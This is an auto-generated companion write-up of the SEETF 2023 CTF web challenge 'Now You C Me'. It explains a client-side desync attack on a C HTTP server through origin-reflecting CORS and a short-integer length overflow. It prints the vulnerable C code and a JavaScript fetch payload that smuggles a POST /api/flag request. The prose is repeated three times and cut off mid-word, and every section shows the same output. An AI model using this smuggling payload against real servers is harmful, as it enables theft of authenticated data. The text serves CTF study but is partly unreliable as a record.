# Now You C Me

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-97F878D04C805CCD`
> Repository: Social-Engineering-Experts/SEETF-2023-Public
> Original path: challs/web/now-you-c-me/README.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/web/now-you-c-me/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** SEETF 2023 Public
**Difficulty:** 

## Description

Can you C the flag though? Note: The HTTP server is not publicly exposed, but you can test locally. Submit your URL for the admin bot to visit. Use the http://chall URL as the target page.

## Concept

Can you C the flag though? Note: The HTTP server is not publicly exposed, but you can test locally. Submit your URL for the admin bot to visit. Use the http://chall URL as the target page.

## Objective

Reproduce the documented solution for Now You C Me and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python

## Phases

### exploitation: Solution

This challenge is inspired by client-side desync research by James Kettle. While this research focused on scenarios involving more than one request-response sequence (one to poison the connection stream, one legitimate), this challenge is meant to be solved with only one request-response sequence. In this challenge, the unauthenticated / URL is publicly readable due to CORS being enabled. This is intended as these public pages should pose no security risk. The authenticated /api/flag API endpoin

```c
// Non authenticated endpoints
#define PUBLIC_RESPONSE_HEADERS printf("Access-Control-Allow-Headers: Authorization\n" \
                                       "Access-Control-Allow-Methods: GET, POST, OPTIONS\n" \
                                       "Access-Control-Allow-Credentials: %s\n" \
                                       "Access-Control-Allow-Origin: %s\n" \
                                       "Content-Type: text/html; charset=UTF-8\n\n", \
                                       request_header("Origin") ? "true" : "false", \
                                       request_header("Origin") ? request_header("Origin") : "*")
```

**Expected:** HTTP/1.1 500 Internal Server Error
Access-Control-Allow-Headers: Authorization
Access-Control-Allow-Methods: GET, POST, OPTIONS
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: http://www.example.com
Content-Type: text/html; charset=UTF-8

HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"flag": "<REDACTED_FLAG>"}

### exploitation: Solution (command 2)

This challenge is inspired by client-side desync research by James Kettle. While this research focused on scenarios involving more than one request-response sequence (one to poison the connection stream, one legitimate), this challenge is meant to be solved with only one request-response sequence. In this challenge, the unauthenticated / URL is publicly readable due to CORS being enabled. This is intended as these public pages should pose no security risk. The authenticated /api/flag API endpoin

```c
short payload_size;

...

payload_size = t2 ? atoi(t2) : 0;
```

**Expected:** HTTP/1.1 500 Internal Server Error
Access-Control-Allow-Headers: Authorization
Access-Control-Allow-Methods: GET, POST, OPTIONS
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: http://www.example.com
Content-Type: text/html; charset=UTF-8

HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"flag": "<REDACTED_FLAG>"}

### exploitation: Solution (command 3)

This challenge is inspired by client-side desync research by James Kettle. While this research focused on scenarios involving more than one request-response sequence (one to poison the connection stream, one legitimate), this challenge is meant to be solved with only one request-response sequence. In this challenge, the unauthenticated / URL is publicly readable due to CORS being enabled. This is intended as these public pages should pose no security risk. The authenticated /api/flag API endpoin

```javascript
fetch("http://app/api/", {method: "POST", credentials: "include", body: "xx\r\nPOST /api/flag HTTP/1.1\r\nHost: x.com\r\nOrigin: http://x.com\r\n\r\n" + "a".repeat(65540 - 66) }).then(r => r.text()).then(data => console.log(data))
```

**Expected:** HTTP/1.1 500 Internal Server Error
Access-Control-Allow-Headers: Authorization
Access-Control-Allow-Methods: GET, POST, OPTIONS
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: http://www.example.com
Content-Type: text/html; charset=UTF-8

HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"flag": "<REDACTED_FLAG>"}

## Source

- Repository: `Social-Engineering-Experts/SEETF-2023-Public`
- Path: `challs/web/now-you-c-me/README.md`
- Commit: `2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/web/now-you-c-me/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
